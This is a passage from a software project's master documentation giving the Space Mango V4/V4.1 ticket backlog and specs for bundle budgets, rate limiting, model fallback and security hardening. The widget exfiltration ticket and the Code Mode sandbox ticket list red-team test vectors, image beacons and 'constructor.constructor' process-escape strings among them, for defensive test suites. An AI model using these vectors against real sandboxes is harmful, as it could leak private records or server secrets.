Dev` | `apps/space-mango-web/src/features/v3-desk/widget-bridge.ts`, `apps/space-mango-web/src/features/v3-desk/CustomWidgetFrame.tsx` | Zero `allow-same-origin`; private `MessageChannel` port handshake reveals widget cleanly without flash; unauthorized entity/write attempts reject safely at host boundary. | `DONE` |
| **`V4-12`** | **W3** | **Home Pins Tray, Pop-Out Card Window & Installable PWA**: Create `HomePinsTray.tsx` displaying user's pinned Cards across Spaces with unpin/reorder/open actions. Create `PopoutCardPage.tsx` rendering any single Card (Tier-A, Living Doc, or Tier-B) cleanly at `/popout/:spaceId/:cardId` for standalone Desktop/PWA windows. Add `apps/space-mango-web/public/manifest.webmanifest` (`display: "standalone"`, Space Mango Orbit icon) and lightweight `sw.js` app-shell cache, link `<link rel="manifest">` in `index.html`, and add `/popout/:spaceId/:cardId` SPA rewrite in `vercel.json`. | `V4 Frontend Portability & PWA Dev` | `apps/space-mango-web/src/features/v3-desk/HomePinsTray.tsx`, `apps/space-mango-web/src/features/v3-desk/PopoutCardPage.tsx`, `apps/space-mango-web/public/manifest.webmanifest`, `apps/space-mango-web/public/sw.js`, `apps/space-mango-web/index.html`, `vercel.json` | Valid PWA manifest & service worker registered safely without breaking API/Auth fetches; `/popout/:spaceId/:cardId` resolves cleanly via Vercel rewrite & SPA entry. | `DONE` |
| **`V4-13`** | **W3** | **Full Desk Integration (`types.ts`, `api.ts`, `BlockRenderer.tsx`, `SpaceDesk.tsx`, `App.tsx`, `v3-desk.css`)**: Expand frontend V4 TypeScript unions (`types.ts`) and typed fetch/SSE client (`api.ts` supporting all 9 V4 endpoints + V4 SSE frames + Stop/Decision helpers). Upgrade `BlockRenderer.tsx` with all 13 field cell/input renderers, all 8 new Tier-A blocks (`calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll`), `RowDetailDrawer` click-to-open integration, and Tier-B `custom-widget` via `CustomWidgetFrame`. Upgrade `SpaceDesk.tsx` to render `NebulaMessageBlocks` + Stop button + Retry button + `clientId`, wire `HomePinsTray`, add Calm Card `...` menu actions (**Pin to Home**, **Move to Space…**, **Copy to Space…**, **Open in Pop-out**), forward Supabase Realtime record updates into open `CustomWidgetFrame`s, and wire `/popout/:spaceId/:cardId` in `App.tsx` + responsive styling in `v3-desk.css`. | `V4 Frontend Desk Integration Dev` | `apps/space-mango-web/src/features/v3-desk/types.ts`, `apps/space-mango-web/src/features/v3-desk/api.ts`, `apps/space-mango-web/src/features/v3-desk/BlockRenderer.tsx`, `apps/space-mango-web/src/features/v3-desk/SpaceDesk.tsx`, `apps/space-mango-web/src/features/v3-desk/v3-desk.css`, `apps/space-mango-web/src/App.tsx` | `npm --prefix apps/space-mango-web run build` (`tsc -b && vite build`) passes with **0 errors**; zero banned jargon in UI copy; all V4 blocks & workflows wired cleanly. | `DONE` |
| **`V4-QA-01`** | **W4** | **V4 Test Authoring (`v4-features.test.js` & Schema Suite Expansion)**: Author comprehensive automated suite `apps/fluid-workspace/test/v4-features.test.js` testing: multi-turn typo (`"make me home renovation all"`) -> confirmation `"yes"` & 1-click button `/decisions` without conflating open Space; `turns/:turnId/stop` + duplicate `clientId` idempotency; `builder.js` layout preservation of LLM views; `widget-synthesizer` security rejections (all forbidden APIs & size limits); Polls CRUD/vote/retract/anonymous identity redaction/close guard; Move & Copy Card (`includeData` true/false + remapping + `403` guard); Home Pins CRUD/reorder/isolation; and `widget-action` RBAC (`403` for viewer). | `V4 QA & Security Verification Engineer` | `apps/fluid-workspace/test/v4-features.test.js`, `tests/v3-space-document.test.js` | Every V4 security invariant and functional flow has deterministic automated coverage with strict assertions. | `DONE` |
| **`V4-QA-02`** | **W4** | **Full Build, Regression, Smoke, Asset & Jargon Audit Execution**: Execute and verify: (1) `npm test`; (2) `node --test apps/fluid-workspace/test/v3-router.test.js apps/fluid-workspace/test/v4-features.test.js`; (3) `npm --prefix apps/space-mango-web run build`; (4) `npm run smoke:package`; (5) Verify staged `dist/` assets (`/brand/space-mango-orbit.png`, 21 `agent-icons`, 100 `app-icons`, `manifest.webmanifest`, `sw.js`); (6) Scan `v3-desk` UI strings for banned internal jargon. Fix any defect discovered and re-run to 100% green. | `V4 QA & Security Verification Engineer` | Verification across entire workspace (bug fixes surgical only if failures found) | All test suites, strict builds, package smoke checks, asset checks, and jargon scans exit `0` after final edit. | `DONE` |

### 7.5 Space Mango V4.1 "Harden, Measure, Modularise" — Next-Build Optimisation Plan `[V4.1 BUILD TARGET]`

> **V4.1 Core Objective:** V4.0 shipped breadth (11 tools, 19 blocks, Tier-B widgets, portability, PWA). V4.1 ships **zero new user-facing surface area** and makes the existing platform **safe, fast, measurable, and modular**. Every V4.1 ticket closes a row in the Drift Register (§2.5). V4.2 begins only after the §7.5.B budgets pass in CI.

#### A. Build Goals & Non-Goals
| Goal | Why it matters for the next build | Non-Goal (explicitly deferred) |
|---|---|---|
| **G1 — Close the Tier-B exfil hole** | A single malicious/hallucinated widget can leak shared family/business records; blocks any public launch. | New widget capabilities (camera, files, network). |
| **G2 — Reliable, bounded LLM spend** | Free-tier model + no rate limits = outages and abuse cost. | Multi-provider BYOK, enterprise billing. |
| **G3 — Hit the speed promise with evidence** | §1.6 targets are core to the brand ("no waiting"), currently unmeasured and contradicted by a 412 KB gzip Desk chunk. | Native/Electron shell. |
| **G4 — Restore modular extractability** | 4k-line files and drifting dual stores make every future feature slower and riskier. | Microservice split / new infra. |
| **G5 — Instrument product & AI quality** | Without a North Star and evals, prompt/model changes are blind. | Full BI warehouse. |
| **G6 — One honest spec** | AGENTS.md requires the master doc to be truthful; D1/D2/D5 mislead every future agent run. | Rewriting historic change-log rows. |

#### B. Hard Performance, Quality & Cost Budgets (CI-Enforced Where Marked)
| Metric | V4.0 Measured | V4.1 Budget | Enforcement |
|---|---|---|---|
| Initial JS (gzip) for authenticated Desk route | ~131 KB `main` + ~412 KB `v3-desk` + ~28 KB `SpaceDesk` ≈ **571 KB** | **≤ 220 KB** initial; Tiptap, Recharts, TanStack, `RowDetailDrawer`, `CustomWidgetFrame`, `PopoutCardPage` lazy | `size-limit` (or Vite manifest check) in CI ✅ |
| LCP on Desk (Moto G Power / Fast 3G profile) | unmeasured | **≤ 2.5 s** p75 | Lighthouse CI on preview deploy ✅ |
| Nebula time-to-first-token | unmeasured | **≤ 1.5 s** p75 | `ai_usage_ledger.ttft_ms` + dashboard |
| Create-Space dispatch → Ready tile | unmeasured | **≤ 8 s** p75, **≤ 15 s** p95 | `v3_subagent_jobs.started_at/ready_at` |
| Builder first-pass valid `AppSpec` rate (no repair) | unmeasured | **≥ 90 %** | Eval harness (§7.5.E) nightly ✅ |
| Tool-selection accuracy on golden intents | unmeasured | **≥ 95 %** (typo + "yes" cases = 100 %) | Eval harness ✅ |
| LLM cost per created Space | unmeasured | **≤ \$0.01** median | `ai_usage_ledger` |
| Max lines per source file (new/touched) | 4,523 | **≤ 800** (hard cap 1,200 with waiver) | Lint rule `max-lines` ✅ |
| Store parity | manual | **100 %** shared contract suite passes on both stores | CI ✅ |
| ESLint errors (web) | 6 | **0** | CI ✅ |

#### C. V4.1 Ticket Backlog (Wave-Ordered, File-Owned, Gate-Driven)
| Ticket | Wave | Scope | Owned Files (indicative) | Hard Acceptance Gate | Closes |
|---|---|---|---|---|---|
| **`V41-00`** *(DONE)* | W0 | **Spec consolidation pass**: resolve `OD-1`; rewrite stale claims in §1.1.5, §1.6, §2.1, §2.2, §3, §5.3, §8 to match reality; document `v3_subagent_jobs` vs `tasks` ownership; fix table counts; move superseded V3 screen notes (§1.4.2) under Historical Reference. | `MASTER_DOCUMENTATION.md`, `README.md` | Zero conflicts between §2.5 (`D1`, `D2`, `D5`, `D6`) and any other section. | D1, D2, D5, D6 |
| **`V41-01`** *(DONE)* | W1 | **Tier-B exfil fix**: CSP `img-src data: blob:`; extend `validateCustomWidgetHtml` to reject absolute `http(s)://` URLs in `src`/`href`/CSS `url()`/`Image`/`srcset`; add `media-src`/`object-src 'none'`; optional host image proxy behind `V41_WIDGET_IMG_POLICY='proxy'`. | `widget-bridge.ts`, `widget-synthesizer.js`, `v41-security.test.js` | Red-team fixtures (image beacon, CSS `url()`, `srcset`, `<a ping>`, `location=`) all rejected statically **and** blocked by CSP. | D4 |
| **`V41-02`** *(DONE)* | W1 | **Model fallback chain & timeouts**: `nebula-llm.js` reads `NEBULA_MODEL_CHAIN`/`BUILDER_MODEL_CHAIN`, per-call timeout, automatic next-model retry on 429/5xx, records `model_used` in ledger. | `nebula-llm.js`, `builder.js`, `nebula-orchestrator.js`, `v41-llm-fallback.test.js` | Simulated 429 on primary → reply served by fallback within budget; static prefix byte-identical across turns. | D10 |
| **`V41-03`** *(DONE)* | W1 | **Gateway rate limiting & AI budget**: Postgres-backed token bucket (`rate_limits` + O(1) `user_daily_ai_spend` via `ephemeral-store.js`) on `/nebula/*`, builds, widget synth, AI tasks; daily `DAILY_AI_BUDGET_MICROCENTS` check. | `modules/v3/{ephemeral-store.js,rate-limit.js,router.js}`, `202612010001_v41_rate_limits.sql` | Burst test returns calm limited response (no raw 429 in UI); `$0-LLM` CRUD unaffected. | D10 |
| **`V41-13`** *(DONE)* | W1 | **Code Mode sandbox fail-closed**: remove `node:vm` fallback in `codemode.js`; enforce CPU/memory/time/`4 KiB` output caps and escape-attempt test suite (`constructor.constructor`, `process`, `require`, prototype pollution). | `codemode.js`, `test/codemode-sandbox.test.js` | All escape fixtures fail; with QuickJS unavailable the analyst fails closed with calm copy. | D13 |
| **`V41-04`** | W2 | **Bundle diet**: route-level + block-level `React.lazy` for Tiptap, Recharts, TanStack Table, drawer, widget frame, pop-out; `manualChunks` per heavy lib; drop legacy V2 from default graph (`ENABLE_LEGACY_V2_BUNDLE=false`). | `vite.config.ts`, `App.tsx`, `BlockRenderer` registry (see `V41-06`) | §7.5.B JS budget green in CI; no regression in Desk feature tests. | D3 |
| **`V41-05`** *(DONE)* | W2a | **Latency telemetry**: add `ttft_ms`, `total_ms`, `tokens_in/out`, `model_used` to `ai_usage_ledger`; `started_at`, `ready_at`, `repair_count` to `v3_subagent_jobs`; 10% sampled client Web Vitals beacon. | `202612010002_v41_telemetry_columns.sql`, `nebula-orchestrator.js`, `subagent-runtime.js`, `router.js`, `src/lib/vitals.ts`, `v41-telemetry.test.js` | Live Postgres columns applied; 9/9 telemetry tests green. | D3, D11 |
| **`V41-06`** | W2b | **Block registry decomposition**: split `BlockRenderer.tsx` into `blocks/<type>/{View.tsx,Editor.tsx,index.ts}` + typed `blockRegistry` (`type → lazy component`) generated from `@space-mango/spec` `BlockType` union so schema and renderer can't drift. | `apps/space-mango-web/src/features/v3-desk/blocks/**` | Each block ≤ 400 lines; adding a block = 1 folder + 1 schema entry; exhaustive-type check fails build on missing renderer. | D8 |
| **`V41-17`** *(DONE)* | W2a | **Internal workspace package (`@space-mango/spec`)**: extracted `src/v3/*` into `packages/space-spec/` (`"private": true`, pure ESM + `zod` only, 0 React/DB/network deps), enabled npm workspaces, re-exported from root `./v3`, and deleted the duplicated 799-line `v3-desk/types.ts`. | `package.json`, `packages/space-spec/**`, `src/v3/index.ts`, `v3-desk/desk/ui-types.ts` | Both backend & frontend import `@space-mango/spec`; `types.ts` deleted; `83/83` tests & web build green. | OD-6, D8 |
| **`V41-14`** *(DONE)* | W2a | **Unified Discriminated Block Registry (`defineBlock`) & Layout Containers**: replaced untyped 60-key `SpaceBlockProps` bag with per-block Zod discriminated schemas; added `stack`, `columns`, `section` (`maxDepth: 3`) + `living-doc` block; auto-generated Builder prompt catalog + error-path delta repair; deleted `OpenUiViewRenderer.tsx`. | `packages/space-spec/src/{block-registry.ts,space-document.ts}`, `builder.js`, `BlockRenderer.tsx`, `tests/v41-block-registry.test.js` | Nested `columns`/`stack`/`section`/`living-doc` validate & render; `OpenUiViewRenderer.tsx` deleted; `83/83` tests green. | D14, D2 |
| **`V41-15`** | W2 | **Universal Notion-Like Living Doc Integration**: refactor Tiptap `SpaceEmbedNode` in `LivingDocCard.tsx` from 6 hardcoded components + `case "space-embed"` shim to a universal block host (`attrs: { block: SpaceBlock }` referencing AppSpec IDs only) rendering **any** registered block from `blockRegistry` via `<BlockNode />`; auto-generate the `/` slash menu from `blockRegistry.filter(b => b.embeddableInDoc)`; support `living-doc` as a first-class block inside `columns`/`stack` layouts and 1-click **"Pin to Card"** / **"Insert into Doc"** from Nebula Chat. | `apps/space-mango-web/src/features/v3-desk/LivingDocCard.tsx`, `apps/space-mango-web/src/features/v3-desk/blocks/**`, `src/v3/space-document.ts` (`redactRestrictedDocEmbeds`) | Any of the 20+ blocks inserts via `/` in Tiptap and respects server-side `redactRestrictedDocEmbeds` + RLS; a Card view renders `Columns([LivingDoc, Table])` cleanly; 0 duplicate embed shims. | D14, D8 |
| **`V41-07`** | W2 | **SpaceDesk decomposition**: extract `useDeskState`, `useNebulaStream`, `useRealtimeSpace`, `CardShell`, `CardMenu`, `ShareSheet`, `ChatPanel` modules; state via one reducer/store (e.g. Zustand) instead of prop-drilled `useState`s. | `SpaceDesk.tsx` → `desk/**` | `SpaceDesk.tsx` ≤ 400 lines; no behaviour change (Playwright V4 suite from `V41-10` green). | D8 |
| **`V41-16`** | W2 | **Keyboard shortcuts & `$0-LLM` Quick Command Palette**: central declarative `shortcuts.ts` registry + `useKeyboardShortcuts` hook (input/Tiptap/iframe focus-safe, macOS `⌘` / Win-Linux `Ctrl` normalization, deterministic `Escape` layer stack), `Mod+K` zero-chrome Command Palette (switch Space, open/hide Card, jump to Home Pin, `+ Add Card`), `Mod+J` toggle Chat, `Mod+1..9` Card/Pin jump, `Mod+[/]` Card tabs, `Mod+Shift+M/F/S` minimize/fullscreen/share, and `Mod+/` (`?`) calm shortcut cheat sheet. | `apps/space-mango-web/src/features/v3-desk/desk/{shortcuts.ts,useKeyboardShortcuts.ts,CommandPalette.tsx,ShortcutHelpModal.tsx}`, `SpaceDesk.tsx`, `PopoutCardPage.tsx` | Zero conflicts with Tiptap editing, inputs, or browser defaults (`Mod+T/W/R/F/C/V/Z`); deterministic `Escape` stack; Playwright keyboard navigation test passes on Chromium + WebKit. | UX / Power-user velocity |
| **`V41-08`** | W2 | **Store contract & backend split**: one shared `store.contract.test.js` run against in-memory and Postgres (Supabase branch or local `supabase start`); split `postgres-store.js`/`store.js` by owning module (`spaces`, `records`, `docs`, `nebula`, `jobs`, `polls`, `pins`); split `nebula-tools.js` one-file-per-tool; fix 6 ESLint errors. | `modules/v3/store/**`, `modules/v3/tools/**`, `test/store.contract.test.js` | Identical contract results on both stores; module folders match §3 ownership table 1:1. | D8, D12 |
| **`V41-18`** | W2 | **Personal Assistant Cross-Space Search, Briefing, Memory & Connector Tools (`11 → 14` Tools)**: add `search_my_spaces` (RLS-scoped cross-Space search & daily/weekly briefing across records, `space_docs.search_tsv`, due dates & active jobs), `manage_memory` (`recall`/`remember`/`forget`), and `query_connector` (read-only OAuth/MCP query; writes via `propose_action`) + "Answer-First Personal Assistant" routing policy so Nebula answers life/process questions from real user context without over-triggering builds. | `modules/v3/tools/{search-my-spaces.js,manage-memory.js,query-connector.js,index.js}`, `modules/v3/{nebula-orchestrator.js,store/search.js}`, `test/v4-features.test.js` | Cross-Space briefing, doc/record lookup, explicit memory forget, and read-only connector queries work end-to-end with strict RLS/per-actor isolation and 0 spurious Space builds. | D15 |
| **`V41-09`** | W3 | **Memory honesty**: either ship embedding writer (`text-embedding` via AI SDK, async post-turn) + HNSW RRF query, or mark HNSW `[DEFERRED]` everywhere. Decide in `OD-4`. | `memory.js`, migration (if shipping) | Recall eval (20 fact/correction pairs) ≥ 90 % top-3, or doc updated to deferred. | D7 |
| **`V41-10`** | W3 | **Real browser E2E for V4**: Playwright specs for Day-0 → build → ready tile, multi-turn typo + "yes", Tier-B widget read/write + `requestAction`, 2-tab realtime sync, share → remix, pop-out, PWA install; run on Vercel preview in CI. | `tests/browser/v4/**`, `.github/workflows/ci.yml` | All specs green on Chromium + WebKit against preview URL. | D9 |
| **`V41-11`** *(DONE)* | W1 | **Product telemetry**: `product_events` table (tenant-scoped, RLS, no PII/record values) + batched `track.ts` client + `POST /api/v3/telemetry/events`; events in §7.5.D. | `202612010003_v41_product_events.sql`, `src/lib/track.ts`, `router.js`, `v41-platform.test.js` | Batched allow-listed events ingest cleanly; WAS & activation funnel ready. | D11 |
| **`V41-12`** *(DONE — offline)* | W2a | **LLM eval harness**: `evals/` with 97 golden cases across 6 suites (`intent-routing`, `appspec-synthesis`, `diff-evolution`, `tier-b-widgets`, `personal-assistant`, `voice-copy`); `scripts/run-evals.js --mode=offline` wired into PR CI (`63ms`) + `--mode=live --model=<id>` ready. | `evals/**`, `scripts/run-evals.js`, `.github/workflows/ci.yml` | Baseline offline scorecard recorded in §9 (`97/97`, `passed: true`). | D11 |
| **`V41-19`** | W3 | **Multi-Persona Synthetic User & Team Simulation Suite (Final Product Acceptance)**: provision 4 isolated dummy test accounts (`Maya` solo consumer, `Arjun` friend/family co-editor, `Priya` SMB owner, `Ravi` employee member) via Supabase Admin API; launch persona tester agents interacting end-to-end (invites, sharing/remix, polls, Living Docs, approvals, RBAC probes, Nebula Q&A, Tier-B widgets) while a background Server/DB Tracer logs every API call, latency, `ai_usage_ledger`, `product_events`, and 24h Supabase logs into `QA_VERIFICATION_LOG.md` with screenshots & bug/UX feedback. | `scripts/provision-persona-accounts.mjs`, `tests/personas/**`, `QA_VERIFICATION_LOG.md`, `docs/assets/qa/**` | All 4 personas complete end-to-end journeys + cross-persona invites/approvals/RBAC probes with `0` uncaught UI errors, `0` 5xx/SQL `23502`/`42501` leaks, and full UX + server telemetry report archived in `QA_VERIFICATION_LOG.md`. | End-to-End Product & Team Proof |

##### Detailed Senior PM Ticket Specifications — Space Mango V4.1 (`V41-00`..`V41-19`)
> *Self-contained engineering blueprint inside the single Master Documentation source of truth (zero parallel spec files). Coding subagents must execute strictly within **Owned Files** and satisfy every **Hard Acceptance Criterion** before marking a ticket done.*

---

###### Wave 0 — Spec Alignment & Governance

**`V41-00` — Master Documentation & README Ground-Truth Consolidation**
- **Wave:** W0 · **Priority:** P0 (Blocker for W1–W3) · **Owner Role:** Product Architect / PM · **Dependencies:** Owner sign-off on `OD-1`..`OD-6` · **Closes:** `D1`, `D2`, `D5`, `D6`
- **Product Demand:** Eliminates misleading claims so every contributor, coding agent, and stakeholder shares one truthful picture of what is live vs. planned.
- **Architectural & Structural Demand:** Enforces the repository's single-source-of-truth contract (`AGENTS.md`): stack claims, database table counts, and component grammars must match `package.json` and live migrations 1:1.
- **Technical Specification:**
  1. Update §1.1.5, §1.6, §2.1, §2.2, §3, §5.3, and §8 to remove uninstalled `@assistant-ui/*` and `@openuidev/*` claims, formalizing the in-house `NebulaMessageBlocks` + `@space-mango/spec` unified block tree.
  2. Document exact table ownership: `v3_subagent_jobs` (async build/widget/analyst jobs) vs. `tasks` (approval waits & bounded AI tasks), and unify all table-count labels to **23 tables**.
  3. Collapse legacy V3 Stitch audit notes (§1.4.2) under a clearly marked Historical Reference sub-section.
  4. Sync `README.md` stack, grammar overview, and developer commands with current V4.0 reality.
- **Owned Files:** `MASTER_DOCUMENTATION.md`, `README.md`
- **Architectural Decision (Locked):** Maintain a single `MASTER_DOCUMENTATION.md` source of truth (zero parallel spec files) with explicit Drift Register overrides and append-only §9 Change Log.
- **Hard Acceptance Criteria:**
  - [x] Zero contradictions between §2.5 Drift Register (`D1`, `D2`, `D5`, `D6`) and any other section of `MASTER_DOCUMENTATION.md`.
  - [x] Every package named as `[IMPLEMENTED]` exists in `package.json`, `apps/fluid-workspace/package.json`, or `apps/space-mango-web/package.json`.
  - [x] `README.md` developer commands verified accurate; zero historic §9 changelog rows altered.

---

###### Wave 1 — Security, Reliability & Spend Guardrails (Parallelizable)

**`V41-01` — Tier-B Custom Widget Zero-Exfiltration Hardening**
- **Wave:** W1 · **Priority:** P0 (Launch Blocker) · **Owner Role:** Security & Sandbox Engineer · **Dependencies:** None · **Closes:** `D4`
- **Product Demand:** Guarantees users and teams can safely run AI-generated custom calculators, timers, and visualizers on private family/business data with zero risk of silent data leakage to external servers.
- **Architectural & Structural Demand:** Enforces defense-in-depth at both **static synthesis time** (`widget-synthesizer.js`) and **runtime browser boundary** (`widget-bridge.ts` CSP) so neither a hallucinated nor adversarial widget can exfiltrate records.
- **Technical Specification:**
  1. Tighten `widget-bridge.ts` CSP from `img-src data: https:` to `img-src data: blob:` (when `V41_WIDGET_IMG_POLICY='data-only'`, default) and add `media-src 'none'; object-src 'none'; child-src 'none'; worker-src 'none'`.
  2. Extend `validateCustomWidgetHtml()` in `widget-synthesizer.js` to reject any external `http://`, `https://`, or protocol-relative `//` URLs inside `src=`, `href=`, `srcset=`, CSS `url(...)`, `new Image()`, `ping=`, `window.location`, `document.location`, `<meta http-equiv="refresh">`, and `<form action=`.
  3. Optionally support `V41_WIDGET_IMG_POLICY='proxy'` allowing only host-signed `/api/v3/media/:hash` paths (never arbitrary `https:`).
  4. Keep `sandbox="allow-scripts"` strictly without `allow-same-origin`.
- **Owned Files:** `apps/space-mango-web/src/features/v3-desk/widget-bridge.ts`, `apps/fluid-workspace/modules/v3/widget-synthesizer.js`, `apps/fluid-workspace/test/v4-features.test.js`
- **Architectural Decision (Locked):** Enforce **dual-layer zero-exfil** (static HTML/JS regex+AST validator at synthesis time AND strict `img-src data: blob:` + `connect-src 'none'` CSP at runtime); reject arbitrary `https:` image URLs completely; if `V41_WIDGET_IMG_POLICY='proxy'` is enabled, allow only host-signed `/api/v3/media/:hash` (max `5 MiB`, SSRF-checked).
- **Hard Acceptance Criteria:**
  - [ ] Red-team unit suite tests ≥ 8 exfil vectors (`new Image().src='https://...'`, `<img srcset>`, CSS `background: url(https://...)`, `<a ping>`, `location.href=`, `<meta refresh>`, `fetch`, `WebSocket`) — **100% rejected** by `validateCustomWidgetHtml()`.
  - [ ] Browser CSP verification confirms runtime block even if HTML bypasses validator; `sandbox="allow-scripts"` strictly omits `allow-same-origin`.
  - [ ] Benign Tier-B widgets (data-URI SVGs, inline styles, `window.__spaceMango` CRUD) continue passing with zero regressions.

**`V41-02` — Multi-Model Fallback Chain, Timeouts & DeepSeek Phase-1 Routing**
- **Wave:** W1 · **Priority:** P0 · **Owner Role:** AI Runtime Engineer · **Dependencies:** `OD-2` · **Closes:** `D10`
- **Product Demand:** Prevents dead-end chat turns and failed Space builds when a single model endpoint rate-limits (`429`) or degrades (`5xx`), while enabling fast DeepSeek-class Phase-1 development with a clean future model switch.
- **Architectural & Structural Demand:** Centralizes all model selection, provider residency pinning, timeouts, and retry-on-fallback inside `nebula-llm.js` so zero provider-specific code leaks into orchestrator, builder, or widget modules.
- **Technical Specification:**
  1. Parse ordered chains from env: `NEBULA_MODEL_CHAIN` (non-reasoning chat models for `<1.5s` TTFT) and `BUILDER_MODEL_CHAIN` (structured-output/coding models for async Builder/Widget/Analyst). Keep `:free` strictly as last-resort fallback.
  2. Configure OpenRouter provider routing preferences (`provider: { ignore: [...], data_collection: 'deny' }`) to enforce non-China zero-data-retention hosts for DeepSeek-class weights.
  3. Enforce per-attempt `AbortSignal.timeout()` (`12s` Nebula first-token, `35s` Builder/Widget), automatically advancing to the next model in the chain on `429`, `502`, `503`, `504`, or timeout.
  4. Return `{ modelUsed, fallbackCount, latencyMs }` to callers for ledger recording (`V41-05`).
  5. **Prompt Prefix Stability (KV-Cache Optimization):** Keep static system instructions and Zod tool definitions byte-identical at the top of every Nebula/Builder call; place all dynamic per-turn state (`Viewing: <Space>`, `runningJobs[]`, timestamps, `recalledMemory`) strictly at the tail to maximize DeepSeek/OpenRouter prompt-cache hit rates.
- **Owned Files:** `apps/fluid-workspace/modules/v3/nebula-llm.js`, `apps/fluid-workspace/modules/v3/builder.js`, `apps/fluid-workspace/modules/v3/widget-synthesizer.js`, `apps/fluid-workspace/test/v4-features.test.js`
- **Architectural Decision (Locked):** Centralize all model chains, timeouts, non-China zero-data-retention OpenRouter provider pinning, and **static-prefix / dynamic-tail KV-cache prompt ordering** inside `nebula-llm.js` (`OD-2`, `OD-7`); stay on Node 22+ Vercel AI SDK (no custom provider SDK forks).
- **Hard Acceptance Criteria:**
  - [ ] Automated test simulates `429` and timeout on model #1 → request seamlessly succeeds on model #2 within budget and reports exact `modelUsed` & `fallbackCount`.
  - [ ] Static system prompt + tool definitions prefix is byte-identical across consecutive turns (verified by unit test; dynamic `Viewing:`/`runningJobs[]`/memory sit strictly at the tail).
  - [ ] If all models fail, API returns structured calm error payload (zero raw HTTP stack traces) and zero hardcoded model strings exist outside `nebula-llm.js`.

**`V41-03` — Gateway Rate Limiting & Daily Per-User AI Budget Guard**
- **Wave:** W1 · **Priority:** P0 · **Owner Role:** Backend Platform Engineer · **Dependencies:** `OD-3` · **Closes:** `D10`
- **Product Demand:** Protects unit economics and service availability during traffic spikes or abuse without ever interrupting a user's day-to-day `$0-LLM` Cards, trackers, or Living Docs.
- **Architectural & Structural Demand:** Extractable middleware (`modules/v3/rate-limit.js`) backed by Supabase Postgres token-bucket state (zero new vendor per `OD-3`, clean interface to swap to Upstash Redis if p95 > `20ms`).
- **Technical Specification:**
  1. Additive migration `supabase/migrations/202612010001_v41_rate_limits.sql` creating `public.rate_limits (bucket_key text PRIMARY KEY, tokens numeric NOT NULL, updated_at timestamptz NOT NULL)` and an **O(1) `public.user_daily_ai_spend (user_id uuid, utc_day date, microcents bigint, PRIMARY KEY (user_id, utc_day))`** counter updated atomically inside `consume_rate_limit_token(...)` RPC (never `SUM(ai_usage_ledger)` on the hot path).
  2. Hide storage behind a thin `modules/v3/ephemeral-store.js` interface (`consumeToken`, `incrementDailySpend`, `setTurnCancelFlag`) using Postgres in V4.1 so swapping to Upstash Redis on `OD-3` triggers is a 1-file adapter swap.
  3. Enforce `RATE_LIMIT_NEBULA_PER_MIN` (default `20`), `RATE_LIMIT_BUILDS_PER_HOUR` (default `30`), and `DAILY_AI_BUDGET_MICROCENTS` ONLY on LLM-invoking routes (`/api/v3/nebula/*`, Space/Widget builds, `/ai-tasks/:id/run`).
  4. Never rate-limit deterministic `$0-LLM` CRUD, Living Doc saves, Polls, Home Pins, or Share reads under AI buckets. Return HTTP `429` with `Retry-After` and calm plain-English copy (*"Nebula is taking a short breather — your Cards and notes work normally meanwhile."*).
- **Owned Files:** `supabase/migrations/202612010001_v41_rate_limits.sql`, `apps/fluid-workspace/modules/v3/{ephemeral-store.js,rate-limit.js,router.js}`, `apps/fluid-workspace/test/v4-features.test.js`
- **Architectural Decision (Locked):** Use an **O(1) `user_daily_ai_spend` upsert counter** updated atomically inside the `consume_rate_limit_token` Postgres RPC behind `modules/v3/ephemeral-store.js` — **never** `SUM(ai_usage_ledger)` on the hot path and **no** premature Redis vendor (`OD-3`; Upstash Redis is a 1-file adapter swap only if p95 > `20ms` / DAU > `10k` / missed `turn:stop` > `2%`).
- **Hard Acceptance Criteria:**
  - [ ] Burst test exceeding `RATE_LIMIT_NEBULA_PER_MIN` triggers calm `429` with `Retry-After` before any LLM call fires.
  - [ ] Exhausting `DAILY_AI_BUDGET_MICROCENTS` (checked in O(1) via `user_daily_ai_spend`) blocks LLM calls while record CRUD, Living Docs, and Polls remain 100% operational (`200`).
  - [ ] Limiter + spend check overhead is `< 20ms` p95 on Postgres and uses `ephemeral-store.js` interface exclusively.

**`V41-13` — Code Mode Sandbox Fail-Closed & Escape Hardening**
- **Wave:** W1 · **Priority:** P0 (Security Blocker for V4.2) · **Owner Role:** Security & Runtime Engineer · **Dependencies:** None · **Closes:** `D13`
- **Product Demand:** Ensures Code Mode analytics (and future V4.2 Space Automations) can never compromise server secrets, environment variables, or other tenants' data.
- **Architectural & Structural Demand:** Eliminates the unsafe `node:vm` fallback in `codemode.js` (Node.js explicitly documents `node:vm` as non-security-boundary) and enforces hard compute ceilings on every sandbox run.
- **Technical Specification:**
  1. Remove `import vm from 'node:vm'` and the `node:vm` execution fallback from `apps/fluid-workspace/modules/v3/codemode.js`.
  2. Require real WASM/isolate execution (`@ai-sdk/code-mode` QuickJS WASM); if unavailable at runtime, **fail closed** returning `{ ok: false, code: 'SANDBOX_UNAVAILABLE' }` with calm user copy (*"Quick analysis isn't available right now — your Cards still work normally."*).
  3. Enforce hard caps per run: `<= 2,000ms` CPU/wall timeout, `<= 64 MiB` memory limit, `<= 50` host tool calls, `<= 5,000` scanned rows, and **`<= 4 KiB` serialized output payload** returned to LLM context (filter/aggregate inside QuickJS before returning).
  4. Author dedicated escape test suite (`test/codemode-sandbox.test.js`) covering `this.constructor.constructor('return process')()`, `process.env`, `require('fs')`, `import('fs')`, `globalThis`, prototype pollution, and infinite loops (`while(true){}`).
- **Owned Files:** `apps/fluid-workspace/modules/v3/codemode.js`, `apps/fluid-workspace/test/codemode-sandbox.test.js`
- **Architectural Decision (Locked):** **Fail closed** on missing QuickJS WASM (permanently delete unsafe `node:vm` fallback), reuse one QuickJS WASM runtime per serverless isolate, and enforce hard compute + **`<= 4 KiB` serialized output cap** inside the sandbox (reject custom `.filters.json` DSL over-engineering).
- **Hard Acceptance Criteria:**
  - [ ] Zero references to `node:vm` in `codemode.js`.
  - [ ] 100% of escape (`constructor.constructor`, `process`, `require`, `globalThis`, prototype pollution) and infinite-loop fixtures terminate cleanly with zero secret leakage.
  - [ ] Output exceeding `4 KiB`, `> 50` tool calls, `> 5,000` scanned rows, or `> 2,000ms` CPU is deterministically capped/terminated; missing QuickJS fails closed with calm user copy.

---

###### Wave 2 — Performance, Modularity, Unified Block Tree & Keyboard UX

**`V41-04` — Frontend Bundle Diet & Route/Block Code-Splitting**
